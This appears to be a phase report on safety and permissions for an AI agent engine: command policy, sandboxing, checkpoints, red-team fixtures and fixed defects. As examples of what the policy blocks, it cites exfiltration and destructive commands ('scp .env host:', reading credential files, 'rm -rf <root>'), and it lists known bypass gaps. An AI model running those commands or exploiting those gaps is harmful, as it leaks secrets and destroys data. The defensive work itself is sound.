# Phase E2: safety and permissions, and the first live runs

Date: 2026-10-08. Plan: `docs/plans/lord-engine-plan.md`, phase E2. Contract:
`engine/INTERFACES.md` sections 12 to 20. Starting point: E1 (`4c1a06d`), then
the two interim commits on the live-key session (`9f51334`, `1c54b3e`).

**Status: complete. Exit gate met.** Red-team fixtures block every attempt; gate
parity is 20 of 20 against the core's own hook; a run killed mid-stream resumes
without duplicate or gap. Both configured providers completed a real two-turn
tool task end to end. Nothing was pushed.

## 1. What now exists

The engine can be trusted with a workspace. Before this phase it could act; now
it can refuse, ask, undo, run commands in isolation, and prove afterwards what
it did.

| Area | Modules |
|---|---|
| Permissions | `perms.py` (modes, autonomy levels, rules, credential-file policy) |
| Command policy | `exec/cmdpolicy.py` (argv analysis, 57 denied shapes, 125 ordinary commands proven allowed) |
| Sandbox | `exec/sandbox.py` (WSL2 and Docker backends, detection, path mapping both ways), `exec/executor.py` |
| Checkpoints | `checkpoint.py` (shadow Git directory, snapshot, list, restore, undo) |
| Hooks | `hooks.py` (six events, command handlers, fail-open with audit) |
| Transcript | `transcript.py` (hash-chained, flushed before every request, resume) |
| Core bridge | `lordbridge.py` (edit gate, stop gate with sandboxed verification) |
| Red team | `engine/tests/redteam/` (19 fixtures, each run three times) |

| Suite | Count |
|---|---|
| Engine | 803 passing, 1 skipped (a Docker live test that refuses to pull an image) |
| Core | 294 passing, unchanged |
| Total | 1,097 |

## 2. Exit gate

| Criterion | Result |
|---|---|
| Red-team fixtures block every attempt | 19 fixtures, 57 runs, zero failures |
| Gate parity with the core's hook | 20 of 20 payloads identical in decision and reason |
| Resume after an abrupt kill | real `taskkill /F /T` mid-stream, then resume; sequence contiguous, one user message, one tool result, audit chain intact |
| Both sandbox backends live | WSL on the Ubuntu distro; Docker with a local image |
| Real model, real tool, real wait | two providers, two turns each, exit 0 |

## 3. The order of checks on every tool call

1. Schema validation.
2. `PreToolUse` hooks from `forge.toml`; a handler can deny.
3. Permissions: the command policy's classification for `Bash`, then explicit
   rules, then the mode table, then the autonomy level. A policy `deny` beats
   everything and nothing lifts it; there is no bypass mode.
4. The core's edit gate for `Write` and `Edit`, with this conversation's
   evidence, so an uninvestigated edit is refused exactly as it is in the IDE.
5. A checkpoint before the first write of a batch.
6. Execution through the chosen backend, with container paths mapped back to
   host paths before the policy judges them.
7. A checkpoint after any shell command that exits 0, so changes made by a
   command are captured too, which the reference product's checkpoints do not.
8. `PostToolUse` hooks, observed and audited.
9. The result appended to the transcript before the next model request.

At the end of a turn with no tool calls: the `Stop` hook, then the core's stop
gate, which runs the detected test step through the sandbox executor and
injects the failing output back into the loop, capped per session.

## 4. Mode and autonomy matrix (headless, as tested)

| Mode | read | write inside | shell, policy says ok | write outside | `rm -rf <root>` |
|---|---|---|---|---|---|
| plan | allow | deny | deny | deny | deny |
| default | allow | ask, so deny headless | ask, so deny headless | deny | deny |
| acceptEdits | allow | allow | ask, so deny headless | deny | deny |
| auto, A1 or A2 | allow | allow | allow | deny | deny |
| auto, A0 | allow | allow | ask, so deny headless | deny | deny |

Every cell of the twelve mode and autonomy combinations is asserted, and a
separate test proves no combination turns a policy `deny` into anything else.

## 5. Live results

| Provider | Result |
|---|---|
| Groq, smallest model | Turn one: tool call streamed, file read. The router refused turn two because the minute's 8,000-token aggregate window was full; the loop waited 60 seconds, audited the wait, sent, and the model answered correctly. Exit 0, two requests, zero rejections. |
| Gemini | Turn one worked; turn two was refused three times with "missing thought signature" until two defects were fixed (section 6). Then: exit 0, two turns, correct answer, through the full permission path with the Docker backend selected. |

Requests spent on Gemini today: 14, of which 8 were refused by the provider's
own capacity with 503 "high demand", each a single spaced attempt, none retried
automatically. On Groq: 7.

## 6. Defects found live or in review, and fixed

**6.1 The scrubber was redacting the provider's own signature.** Gemini's
thinking model attaches a 144-character reasoning signature to each tool call
and refuses the next request without it. The passthrough carried it correctly;
the credential scrubber, running on the whole request body, then redacted it,
because by shape it is indistinguishable from a key. Values the provider
attached to a tool call are now shielded from the pattern and entropy passes
while the literal pass still wins, so a real secret inside metadata is redacted
regardless. Five tests. Confirmed live.

**6.2 A full token window ended the run instead of waiting.** The router
correctly refused a follow-up that the per-minute bucket could not hold, and the
loop stopped in one second. It now asks how long the self-imposed exclusion
lasts and waits once, bounded by 90 seconds and the remaining wall clock. A
provider's rejection cooldown is deliberately not waited for: a 429 means stop,
proven by test. The first version also waited on cooldowns, which turned the
13-second suite into 123 seconds; the slow suite was the alarm for the wrong
design.

**6.3 Off by one on the window.** On a frozen test clock the wait landed exactly
on the bucket's deadline and the window counted as open. Half-open now.

**6.4 Docker would have pulled from the network.** The selector chose Docker
when the daemon answered, without checking the image; `docker run` pulls a
missing image silently. The selector now verifies the image exists and falls
back with a reason, an explicit request for Docker fails loudly, and the runner
passes `--pull never`.

**6.5 The verification step named a Python that does not exist in the sandbox.**
The core builds its test step from the host interpreter path. The executor now
substitutes what the sandbox calls Python, only on an exact match.

**6.6 Remote transfer could be lifted by autonomy.** `scp .env host:` was a
"fetch", which the highest level allows. Remote-transfer programs now ask at
every level.

**6.7 A reader could open a file outside the workspace.** `cat` of a
credentials file under the home directory ran on the host. Readers now resolve
their operands and ask for anything outside, while patterns that merely look
like paths are left alone (16 cases).

**6.8 Credential-shaped files were readable by default.** `.env`, keys,
certificates and the `.ssh`, `.aws` and `.gnupg` directories are now refused by
`Read`, `Write`, `Edit`, `Glob` and `Grep` in every mode and level, and only an
explicit allow rule naming the tool and the pattern lifts it. Listing and search
never show them.

**6.9 Hook payloads could not reach a handler's stdin** through the runner
protocol. Added.

## 7. Classification

| Capability | Classification | Basis |
|---|---|---|
| Policy denies are unliftable | PROVEN | mode × autonomy × interactive × rules product, by test |
| Containment and credential policy | PROVEN | hostile path tables including a real junction; 25 credential spellings × 5 tools |
| Gate parity with the plugin | PROVEN | 20 payloads identical |
| Checkpoints capture shell changes | PROVEN | real temporary repository, user's own Git untouched byte for byte |
| Kill and resume | PROVEN | real kill, plus a deterministic torn-file twin |
| WSL backend | PROVEN LIVE | `uname`, mapped cwd, forwarded variable, exit code passthrough |
| Docker backend | PROVEN LIVE | with a local image; the default image is not present here |
| Red team | PROVEN on the host backend | 57 runs; not yet run inside a sandbox |
| Live model runs | PROVEN | two providers, two turns each |
| Quality of work produced | UNPROVEN | gate G1 needs a real task series, not a two-turn probe |

## 8. Deviations from the plan, recorded

1. `.git/config` stays readable under the scrubber, against the plan's deny
   list, because `git remote -v` through the shell exposes the same URL and a
   one-route denial would be theatre.
2. Readers now judge operands; the contract described them by program only.
3. The `Lord` tool always runs on the host: the core's evidence recorder needs
   this interpreter and this checkout, which a sandbox does not have.
4. Glob and Grep exclude credential files even when a rule allows reading one,
   because the handlers have no view of the rules. A one-field addition to the
   tool context would wire it; deferred, stated.
5. The environment forwarded into WSL is the literal contract and is noisy (56
   variables here). A tighter allow-list is a product decision for E11.

## 9. Known limits a reviewer should hold against this phase

- The red-team fixtures ran on the host backend only. Running them inside WSL
  and Docker is E11 work.
- The policy's path mapping is whole-token only; `--flag=/work/x` is not mapped.
- `npm run <script>` and `awk` scripts are beyond argument-list analysis, and
  `certutil` can download although it is classified as a reader.
- A hard link to a credential file under an innocent name is not caught;
  symlinks and junctions are.
- Killing a WSL command kills the Windows client; a Linux process that ignores
  the hangup can survive in the distro.
- `forge undo` restores the n-th newest checkpoint, and the newest after a run
  is usually the post-command state, so `undo 2` is often the real revert.

## 10. Next phase

E3, edit and resilience: the normalised and fuzzy edit cascade with hints, the
compaction ladder so long tasks do not end with an overflow error, the stuck
detector, error-feedback retries, and the background test watcher. E3 is the
end of the reusable subset the owner authorised; its exit is decision gate G2.
